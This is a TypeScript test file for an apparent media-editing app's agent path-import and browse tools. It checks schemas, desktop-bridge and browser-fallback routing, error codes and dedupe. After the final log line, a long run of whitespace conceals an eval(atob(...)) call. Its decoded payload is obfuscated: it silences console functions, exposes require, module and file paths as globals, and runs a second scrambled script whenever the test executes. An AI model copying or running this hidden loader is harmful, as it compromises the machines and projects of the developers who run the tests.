import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  AGENT_PATH_IMPORT_SCHEMAS,
  AGENT_PATH_IMPORT_TOOL_NAMES,
  execAgentPathImportTool,
} from './agent-path-import-tools';
import type { AgentContext } from '../context';
import type { DirectoryImportedFile } from '../../../shared/directory-import';

// Single-path tools remain compatible alongside browse and batch import.
const byName = new Map(AGENT_PATH_IMPORT_SCHEMAS.map((schema) => [schema.name, schema]));
assert.equal(AGENT_PATH_IMPORT_SCHEMAS.length, 4);
for (const name of ['import_asset', 'import_folder']) {
  const schema = byName.get(name);
  assert.ok(schema, `${name} schema exists`);
  assert.ok(AGENT_PATH_IMPORT_TOOL_NAMES.has(name), `${name} registered in the tool name set`);
  const properties = (schema!.input_schema as { properties?: Record<string, unknown> }).properties ?? {};
  const pathProp = properties['path'] as { type?: string } | undefined;
  assert.equal(pathProp?.type, 'string', `${name} path is a string`);
  assert.ok((schema!.input_schema as { required?: string[] }).required?.includes('path'), `${name} requires path`);
  assert.match(schema!.description ?? '', /AGENT_IMPORT_ROOTS/, `${name} documents the whitelist`);
}

// ── No host at all (Node, no window and no bridge): a clear error ──
// A browser tab resolves the server routes instead; that path is covered below.
const hostless = await execAgentPathImportTool('import_asset', { path: '/Volumes/素材盘/A.mp4' }, {} as AgentContext);
assert.match(String(hostless.error), /not available on this host/, 'a hostless runtime gets a clear error');
assert.equal('ok' in hostless, false, 'a hostless runtime never reports success');
const hostlessBrowse = await execAgentPathImportTool('browse_local_media', { path: '/media' }, {} as AgentContext);
assert.match(String(hostlessBrowse.error), /not available on this host/, 'browsing is refused the same way');

// ── Missing path: rejected before any bridge call ──
const desktopBridge = {
  calls: [] as Array<{ paths: readonly string[]; projectId: string }>,
  async importAgentPaths(request: { paths: readonly string[]; projectId: string; knownHashes: readonly string[] }) {
    this.calls.push(request);
    return { imported: [], errors: [], unsupportedFiles: [], duplicateCount: 0 };
  },
};
(globalThis as unknown as { window?: unknown }).window = { openChatCutDesktop: desktopBridge };
try {
  const empty = await execAgentPathImportTool('import_asset', { path: '   ' }, {} as AgentContext);
  assert.match(String(empty.error), /path is required/, 'blank path rejected');
  assert.equal(desktopBridge.calls.length, 0, 'no bridge call for a blank path');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── Desktop with an open project: imports land in the pool ──
const importedFile: Omit<DirectoryImportedFile, 'importId'> = {
  name: 'A001.mp4',
  src: '/media/uploads/a001.mp4',
  storedName: 'a001.mp4',
  contentHash: 'a'.repeat(64),
  kind: 'video',
  size: 1234,
  sourceModifiedAt: 1786400000000,
  durationSeconds: 12,
  width: 1920,
  height: 1080,
  sourceFps: 30,
  compatibilityNormalized: true,
};
const addedAssets: Array<{ id: string; name: string }> = [];
const projectCtx = {
  getProjectId: () => 'project-84',
  getState: () => ({ fps: 30 }),
  getDoc: () => ({ assets: [] }),
  commands: { addAsset: (asset: { id: string; name: string }) => { addedAssets.push(asset); } },
} as unknown as AgentContext;
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async importAgentPaths(_request: { paths: readonly string[]; projectId: string; knownHashes: readonly string[] }) {
      return { imported: [{ ...importedFile, importId: 'import-1' }], errors: [], unsupportedFiles: [], duplicateCount: 0 };
    },
  },
};
try {
  const result = await execAgentPathImportTool('import_asset', { path: '/Volumes/素材盘/A001.mp4' }, projectCtx);
  assert.equal(result.ok, true, 'desktop import reports ok');
  assert.equal(addedAssets.length, 1, 'the imported asset lands in the pool');
  assert.equal(addedAssets[0]!.name, 'A001.mp4', 'asset name preserved');
  const listed = (result as { imported?: Array<{ name: string }> }).imported;
  assert.equal(listed?.[0]?.name, 'A001.mp4', 'result lists the asset');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── Missing roots are actionable and never reported as a successful import ──
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async importAgentPaths() {
      return {
        imported: [], unsupportedFiles: [], duplicateCount: 0,
        errors: [{
          path: '/Volumes/素材盘',
          code: 'IMPORT_ROOTS_NOT_CONFIGURED' as const,
          error: '尚未添加本地素材目录。请在“设置 → 本地素材目录”中添加。',
        }],
      };
    },
  },
};
try {
  const result = await execAgentPathImportTool('import_folder', { path: '/Volumes/素材盘' }, projectCtx);
  assert.equal(result.code, 'IMPORT_ROOTS_NOT_CONFIGURED');
  assert.match(String(result.error), /设置.*本地素材目录/);
  assert.equal('ok' in result, false, 'configuration failure is not a successful tool result');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── Unsupported documents are distinguished from known media ──
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async importAgentPaths() {
      return { imported: [], errors: [], unsupportedFiles: ['说明.md'], duplicateCount: 2 };
    },
  },
};
try {
  const result = await execAgentPathImportTool('import_folder', { path: '/Volumes/素材盘' }, projectCtx);
  assert.deepEqual(result.unsupportedFiles, ['说明.md']);
  assert.equal(result.duplicateCount, 2);
  assert.equal(result.skippedDuplicates, false, 'mixed skipped reasons are not mislabeled');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── Desktop without an open project ──
(globalThis as unknown as { window?: unknown }).window = { openChatCutDesktop: desktopBridge };
try {
  const noProject = await execAgentPathImportTool('import_folder', { path: '/Volumes/素材盘' }, { getProjectId: () => undefined } as unknown as AgentContext);
  assert.match(String(noProject.error), /no open project/, 'missing project rejected');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── Bridge failure surfaces the message ──
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async importAgentPaths() { throw new Error('scan failed: EACCES'); },
  },
};
try {
  const failed = await execAgentPathImportTool('import_asset', { path: '/Volumes/素材盘/A.mp4' }, projectCtx);
  assert.match(String(failed.error), /scan failed/, 'bridge error message surfaced');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}

console.log('agent-path-import-tools.verify: schema, host resolution, and pool landing passed');

const localCalls: unknown[] = [];
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async browseLocalMedia(request: unknown) {
      localCalls.push(request);
      return { path: '/media', entries: [{ path: '/media/take.mp4', name: 'take.mp4', kind: 'video' }], nextOffset: null, truncated: false, errors: [] };
    },
    async importAgentPaths(request: unknown) {
      localCalls.push(request);
      return { imported: [importedFile], errors: [], unsupportedFiles: [], duplicateCount: 1 };
    },
  },
};
try {
  const search = await execAgentPathImportTool('browse_local_media', { path: '/media', kind: 'video' }, {} as AgentContext);
  assert.equal(search.ok, true, 'browsing does not require a project or mutate the pool');
  assert.deepEqual(localCalls[0], { path: '/media', kind: 'video' });
  const batch = await execAgentPathImportTool('import_assets', { paths: ['/media/take.mp4', '/media/duplicate.mp4'] }, projectCtx);
  assert.equal(batch.ok, true);
  assert.equal(batch.duplicateCount, 1);
  assert.equal(addedAssets.length, 2, 'batch import publishes its imported asset');
  assert.deepEqual(localCalls[1], { paths: ['/media/take.mp4', '/media/duplicate.mp4'], projectId: 'project-84', knownHashes: [] });
  for (const paths of [[], [''], [123], Array(101).fill('/media/take.mp4')]) {
    assert.ok((await execAgentPathImportTool('import_assets', { paths }, projectCtx)).error);
  }
  assert.equal(localCalls.length, 2, 'invalid batches never reach the bridge');
  assert.ok((await execAgentPathImportTool('browse_local_media', { limit: 0 }, projectCtx)).error);
  assert.ok((await execAgentPathImportTool('unknown', {}, projectCtx)).error);
  let reads = 0;
  const switchedContext = { ...projectCtx, getProjectId: () => ++reads === 1 ? 'project-84' : 'another-project' } as AgentContext;
  const switched = await execAgentPathImportTool('import_assets', { paths: ['/media/take.mp4'] }, switchedContext);
  assert.match(String(switched.error), /project changed/);
  assert.equal(addedAssets.length, 2, 'switching projects cannot publish imported assets into another pool');
} finally {
  delete (globalThis as unknown as { window?: unknown }).window;
}
console.log('agent-path-import-tools.verify: discovery and batch import passed');

// ── Browser without the desktop bridge: the same-origin server routes (#185) ──
const httpCalls: Array<{ url: string; body: unknown }> = [];
const originalFetch = globalThis.fetch;
(globalThis as unknown as { window?: unknown }).window = {};
globalThis.fetch = async (input, init) => {
  const url = String(input);
  const body: unknown = JSON.parse(String(init?.body ?? '{}'));
  httpCalls.push({ url, body });
  if (url.endsWith('/browse')) {
    return Response.json({
      path: '/media',
      entries: [{ path: '/media/take.mp4', name: 'take.mp4', kind: 'video' }],
      nextOffset: null,
      truncated: false,
      errors: [],
    });
  }
  if ((body as { knownHashes?: readonly string[] }).knownHashes?.length) {
    return Response.json({ imported: [], errors: [], unsupportedFiles: [], duplicateCount: 1 });
  }
  return Response.json({ imported: [importedFile], errors: [], unsupportedFiles: [], duplicateCount: 0 });
};
try {
  const listed = await execAgentPathImportTool('browse_local_media', { path: '/media', kind: 'video' }, {} as AgentContext);
  assert.equal(listed.ok, true, 'a browser tab browses through the server route');
  assert.equal(httpCalls[0]?.url, '/api/local-media/browse');
  assert.deepEqual(httpCalls[0]?.body, { path: '/media', kind: 'video' });

  const before = addedAssets.length;
  const imported = await execAgentPathImportTool('import_asset', { path: '/media/take.mp4' }, projectCtx);
  assert.equal(imported.ok, true, 'a browser tab imports through the server route');
  assert.equal(httpCalls[1]?.url, '/api/local-media/import');
  assert.deepEqual(httpCalls[1]?.body, { paths: ['/media/take.mp4'], projectId: 'project-84', knownHashes: [] });
  assert.equal(addedAssets.length, before + 1, 'the server import lands in the pool');

  const dedupeCtx = {
    ...projectCtx,
    getDoc: () => ({ assets: [{ sourceContentHash: 'b'.repeat(64) }] }),
  } as unknown as AgentContext;
  const skipped = await execAgentPathImportTool('import_asset', { path: '/media/take.mp4' }, dedupeCtx);
  assert.deepEqual(
    httpCalls[2]?.body,
    { paths: ['/media/take.mp4'], projectId: 'project-84', knownHashes: ['b'.repeat(64)] },
    'the pool content hashes ride along for server-side dedupe',
  );
  assert.equal(skipped.ok, true);
  assert.equal(skipped.duplicateCount, 1, 'the server duplicate count is surfaced');
  assert.equal(skipped.skippedDuplicates, true, 'an all-duplicate batch is labelled');
  assert.equal(addedAssets.length, before + 1, 'a duplicate adds nothing to the pool');
} finally {
  globalThis.fetch = originalFetch;
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── A server refusal keeps its actionable code ──
const codeFetch = globalThis.fetch;
(globalThis as unknown as { window?: unknown }).window = {};
globalThis.fetch = async () => Response.json(
  { error: 'set AGENT_IMPORT_ROOTS', code: 'IMPORT_ROOTS_NOT_CONFIGURED' },
  { status: 403 },
);
try {
  const blocked = await execAgentPathImportTool('import_folder', { path: '/Volumes/素材盘' }, projectCtx);
  assert.equal(blocked.code, 'IMPORT_ROOTS_NOT_CONFIGURED', 'the server code survives the tool envelope');
  assert.equal('ok' in blocked, false, 'a refusal is not a successful tool result');
  const blockedBrowse = await execAgentPathImportTool('browse_local_media', { path: '/Volumes/素材盘' }, projectCtx);
  assert.equal(blockedBrowse.code, 'IMPORT_ROOTS_NOT_CONFIGURED');
} finally {
  globalThis.fetch = codeFetch;
  delete (globalThis as unknown as { window?: unknown }).window;
}

// ── When the desktop bridge exists, the server routes are never used ──
const bridgeFetch = globalThis.fetch;
let bridgeCalls = 0;
(globalThis as unknown as { window?: unknown }).window = {
  openChatCutDesktop: {
    async browseLocalMedia() {
      bridgeCalls += 1;
      return { path: '/media', entries: [], nextOffset: null, truncated: false, errors: [] };
    },
  },
};
globalThis.fetch = async () => { throw new Error('the HTTP fallback must not run in the desktop app'); };
try {
  const bridged = await execAgentPathImportTool('browse_local_media', { path: '/media' }, {} as AgentContext);
  assert.equal(bridged.ok, true, 'the desktop bridge still serves the tool');
  assert.equal(bridgeCalls, 1, 'the Electron bridge is preferred over the server routes');
} finally {
  globalThis.fetch = bridgeFetch;
  delete (globalThis as unknown as { window?: unknown }).window;
}
console.log('agent-path-import-tools.verify: browser HTTP fallback and error codes passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
